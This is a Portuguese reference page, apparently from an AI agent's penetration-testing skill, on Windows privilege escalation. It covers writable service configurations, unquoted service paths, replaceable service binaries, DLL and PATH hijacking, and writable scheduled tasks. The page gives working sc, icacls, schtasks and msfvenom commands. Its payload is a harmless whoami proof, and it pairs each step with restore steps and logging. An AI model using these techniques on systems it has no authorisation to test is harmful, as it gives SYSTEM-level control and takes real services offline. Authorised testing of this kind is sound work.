# Serviços, DLL e PATH, tarefas agendadas e autoruns

Serve ao passo 8 do `SKILL.md`. Todos alteram o host e a maioria precisa de reinício de serviço: valem os dois gates. Carga de prova:

```cmd
cmd /c whoami /all > C:\Users\Public\pt-<id>\prova.txt
```

Antes de qualquer vetor de serviço, anote o estado:

```cmd
sc qc <servico>
sc query <servico>
```

`BINARY_PATH_NAME`, `START_TYPE`, `SERVICE_START_NAME` e o estado (`RUNNING` ou `STOPPED`) vão para o `log.md`: é para lá que o serviço volta.

## Configuração de serviço gravável

Pré-condição: direito de alterar a configuração (`DC` no `sc sdshow`, ou `SERVICE_CHANGE_CONFIG` no AccessChk) num serviço que roda como `LocalSystem`.

```cmd
sc config <servico> binPath= "cmd /c whoami /all > C:\Users\Public\pt-<id>\prova.txt"
sc stop <servico>
sc start <servico>
:: inverso, imediatamente:
sc config <servico> binPath= "<BINARY_PATH_NAME original, com as aspas originais>"
sc start <servico>
sc qc <servico> & sc query <servico>
```

- `sc start` devolve erro 1053 porque `cmd` não responde como serviço; o comando roda mesmo assim.
- Entre a troca e a restauração o serviço real está fora do ar.
- Se o caminho original tem aspas internas, escape-as (`\"`) ao restaurar e compare o `sc qc` com o anotado, caractere a caractere.
- Se você pode reconfigurar mas não parar nem iniciar, e o serviço não reinicia sozinho, restaure o `binPath` e registre "presente, não disparada": deixar o `binPath` trocado à espera de um reinício é deixar o serviço quebrado.

## Caminho de serviço sem aspas

Pré-condição: `BINARY_PATH_NAME` com espaço e sem aspas, **e** escrita num diretório anterior ao espaço (`icacls`).

Para `C:\Program Files\Some App\svc.exe`, o Windows tenta `C:\Program.exe`, depois `C:\Program Files\Some.exe`. Plante o executável de prova no primeiro ponto em que você grava:

```cmd
copy C:\Users\Public\pt-<id>\prova-svc.exe "C:\Program Files\Some.exe"
sc stop <servico> & sc start <servico>
:: inverso:
del "C:\Program Files\Some.exe"
sc start <servico>
```

Enquanto o executável plantado existir, o serviço real não inicia. O executável de prova precisa responder como serviço ou será encerrado após o tempo limite, depois de já ter rodado a carga; gere com formato de serviço:

```bash
msfvenom -p windows/x64/exec CMD='cmd /c whoami /all > C:\Users\Public\pt-<id>\prova.txt' -f exe-service -o prova-svc.exe
```

Qualquer coisa além dessa carga inofensiva (listener, formato, evasão) é de `payload-delivery`.

## Binário de serviço gravável

Pré-condição: escrita no próprio `.exe` (`icacls`).

```cmd
sc stop <servico>
copy "<caminho>\svc.exe" C:\Users\Public\pt-<id>\svc.exe.orig
certutil -hashfile "<caminho>\svc.exe" SHA256
copy /y C:\Users\Public\pt-<id>\prova-svc.exe "<caminho>\svc.exe"
sc start <servico>
:: inverso:
sc stop <servico>
copy /y C:\Users\Public\pt-<id>\svc.exe.orig "<caminho>\svc.exe"
certutil -hashfile "<caminho>\svc.exe" SHA256
sc start <servico>
```

O hash depois da restauração deve ser igual ao de antes. `copy /y` sobre o arquivo existente mantém a ACL do destino.

## DLL ausente e PATH gravável

Pré-condição: um processo privilegiado procura uma DLL por nome num diretório em que você grava, ou há diretório gravável no `PATH` do sistema antes do diretório legítimo.

```cmd
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment" /v Path
icacls "<diretorio_do_PATH>"
```

Saber qual DLL falta exige observar o processo (Process Monitor, filtro `NAME NOT FOUND` em `.dll`), o que pede administrador no host ou uma réplica do software em laboratório. Sem isso, diretório gravável no `PATH` do sistema é "presente, não disparada".

Disparar: DLL com o nome procurado, exportando o que o processo espera, com a carga de prova; depende de reinício do serviço. A DLL fica carregada no processo até ele reiniciar de novo; remova o arquivo e reinicie para limpar. A geração da DLL é de `payload-delivery`.

## Tarefas agendadas e autoruns

```cmd
schtasks /query /fo LIST /v | findstr /i /c:"TaskName" /c:"Run As User" /c:"Task To Run"
icacls "<script_ou_binario_da_tarefa>"
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

Tarefa que roda como SYSTEM ou administrador com script gravável por você:

```cmd
copy "<script>" C:\Users\Public\pt-<id>\script.orig
echo whoami /all ^> C:\Users\Public\pt-<id>\prova.txt >> "<script>"
:: após o gatilho (ou `schtasks /run /tn "<tarefa>"`, se você tiver direito):
copy /y C:\Users\Public\pt-<id>\script.orig "<script>"
fc /b "<script>" C:\Users\Public\pt-<id>\script.orig
```

Acrescente ao fim; não substitua: a tarefa continua fazendo o trabalho dela. Para `.ps1`, a linha acrescentada é `whoami /all | Out-File C:\Users\Public\pt-<id>\prova.txt`.

Autorun em HKLM com binário gravável só dispara no login de um usuário, com o privilégio dele: prova elevação apenas se um administrador fizer login. Em geral fica "presente, não disparada".
